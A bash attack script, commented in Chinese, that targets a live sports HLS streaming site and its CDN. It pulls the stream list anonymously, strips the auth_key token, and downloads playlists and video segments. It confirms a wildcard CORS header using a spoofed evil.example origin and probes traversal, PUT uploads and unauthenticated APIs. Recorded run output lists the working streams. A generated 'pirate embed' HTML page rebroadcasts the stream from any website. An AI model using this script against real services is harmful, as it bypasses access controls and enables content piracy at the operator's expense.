#!/usr/bin/env bash
# VSport 类 HLS 直播站：匿名取源 -> 去 auth_key -> 拉 TS -> 证 CORS 全通（可被任意站点嵌入盗播）
# 用法: 改 MIRROR / CDN / STREAM 后 bash cors_embed_piracy.sh
# 注意: 拉 CDN 必须 --noproxy '*'；主站直连超时/被封时走同应用镜像域名
set -u
MIRROR='http://<MIRROR_HOST>'          # 同一应用入口；主入口为 https://<MAIN_HOST>
CDN='https://<CDN_HOST>'               # 播放 CDN（Server: Bytedance NSS）
STREAM='/sport/202_5764027_1.m3u8'     # 取自 videoList 的 liveM3u8，去掉 ?auth_key=
UA='Mozilla/5.0 Chrome/120'

echo '== 1. 匿名取源 =='
curl -sSk --noproxy '*' -A "$UA" "$MIRROR/api/live/video/videoList" -o vl.json \
     -w 'videoList %{http_code} %{size_download}\n'
python3 - <<'EOF'
import json
d=json.load(open('vl.json'))
data=d.get('data') or []
print('code=%s entries=%d unique_fbId=%d' % (d.get('code'), len(data), len({i.get('fbId') for i in data})))
EOF

echo '== 2. 去 key 拉 m3u8 =='
curl -sSk --noproxy '*' -A "$UA" -H 'Referer: http://evil.example/' "$CDN$STREAM" \
     -o s.m3u8 -D hdr.txt -w 'm3u8 %{http_code} %{size_download} %{content_type}\n'
grep -iE '^(server|access-control-allow-origin|content-type)' hdr.txt
head -3 s.m3u8

echo '== 3. 拉首分片（紧接上一步，滑窗内） =='
SEG=$(grep -m1 '\.ts' s.m3u8)
curl -sSk --noproxy '*' -A "$UA" "$CDN/sport/$SEG" -o seg.ts \
     -w 'ts %{http_code} %{size_download} %{content_type}\n'
file seg.ts

echo '== 4. CORS 预检 + 实请求 =='
curl -sk --noproxy '*' -X OPTIONS -H 'Origin: https://evil.example' \
     -H 'Access-Control-Request-Method: GET' -D - -o /dev/null "$CDN$STREAM" \
     | grep -i '^access-control'
curl -sk --noproxy '*' -H 'Origin: https://evil.example' -D - -o /dev/null "$CDN$STREAM" \
     | grep -i '^access-control'

echo '== 5. 边界阴性对照（防夸大） =='
curl -sk --noproxy '*' -o /dev/null -w 'dirlist /sport/ %{http_code}\n' "$CDN/sport/"
curl -sk --noproxy '*' -o /dev/null -w 'traversal %{http_code}\n' "$CDN/sport/../../"
curl -sk --noproxy '*' -X PUT --data 'x' -o /dev/null -w 'put-new %{http_code}\n' "$CDN/sport/zz_probe_1.txt"
# 无 token 对照：应 401
curl -sSk --noproxy '*' "$MIRROR/api/live/video/detail?fbId=1" -w ' %{http_code}\n'
curl -sSk --noproxy '*' "$MIRROR/api/user/auth/dragVerity" -w ' %{http_code}\n'

# ---- 2026-11-03 14:00-14:10Z 实战回显（镜像直连，无代理） ----
# videoList  200 33,336B code=200 entries=100 unique_fbId=100 (201_ x48 / 202_ x52)
#   样例 {"fbId":5857840,"liveM3u8":"https://<CDN>/sport/202_5701398_1.m3u8?auth_key=<REDACTED>"}
# m3u8      200 402B application/x-mpegurl Server: Bytedance NSS Access-Control-Allow-Origin: *
#   #EXTM3U
#   #EXTINF:5.000,
#   202_5764027_1-ss-3143523804-1793711611-20261103T140415.ts?volcDst=<REDACTED>
# ts        200 1,566,604B video/MP2T   file=MPEG transport stream data
# OPTIONS   200 Access-Control-Allow-Origin: *  Allow-Methods: GET,OPTIONS  Expose-Headers: X-Server-Ip
# GET+Origin 200 Access-Control-Allow-Origin: *
# dirlist   /sport/ 400 bad request ; traversal 400/301 ; put-new 400（读回 400）
# 批量      m3u8_noauth_ok=8/100  ts_ok=8/8  bytes_sampled=2,400,000
#           其余 92 路 404 + X-File-Origin-Status: 404 = 当前无活动流，非鉴权拒绝
#           成功样例 fbId 5857843/5857840/5857830/5857795/5332040/5332035/5668674/5907679
# 枚举      280 个 ±1..±3 邻居流号 0 命中
# 时间窗    分片秒数 ±1 / ±600 -> 404，仅当前 -> 200
# 对照      /api/live/video/detail 无 token -> {"msg":"令牌不能为空","code":401}
#           /api/user/auth/dragVerity -> {"code":200,"data":[{"id":1001,"dragName":"极验","weight":3}]}
#           登录/注册 12 组合 + countryCode=CN -> "图形验证码二次校验失败"

cat > proof_embed.html <<'HTML'
<!doctype html><meta charset=utf-8><title>pirate embed</title>
<video id=v controls width=800></video>
<script src="https://cdn.jsdelivr.net/npm/hls.js@latest"></script>
<script>
  var src = 'https://<CDN_HOST>/sport/202_5764027_1.m3u8';   // 无 auth_key
  var v = document.getElementById('v');
  if (window.Hls && Hls.isSupported()) { new Hls().attachMedia(v).loadSource(src); }
  else { v.src = src; }
</script>
HTML
echo 'proof_embed.html written: 在任意域打开，能出画面即证明 ACAO:* 可被第三方嵌入盗播'